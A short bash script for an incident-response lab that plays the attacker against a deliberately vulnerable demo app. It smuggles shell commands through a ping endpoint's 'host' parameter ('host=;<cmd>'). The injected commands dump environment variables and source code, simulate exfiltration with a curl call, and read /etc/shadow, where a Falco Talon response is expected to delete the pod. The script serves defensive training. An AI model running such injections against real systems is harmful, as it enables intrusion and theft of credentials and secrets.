#!/usr/bin/env bash
# Play the attacker for the incident response scenario. Lab only.
# Sends commands to the vulnerable clean-demo-app in stage, 20 seconds apart.
#
# Usage:  ./incident.sh <k3s-node-ip>
set -euo pipefail

NODE="${1:?usage: incident.sh <k3s-node-ip>}"
STEP="${STEP:-20}"

run() {
  echo "$(date +%T)  $1"
  # The pod can be deleted while it is answering, so a failed request is fine.
  curl -s -m 10 -o /dev/null -G "http://${NODE}:30002/api/ping" --data-urlencode "host=;$1" || true
  sleep "$STEP"
}

run "whoami"
run "id"
run "env"
run "cat server.js"
run "curl -s http://example.com"   # stands in for sending data out
run "cat /etc/shadow"              # Falco Talon deletes the pod here
run "id"                           # the attacker comes back to the new pod

echo "Done. Now switch sides: you are the analyst."
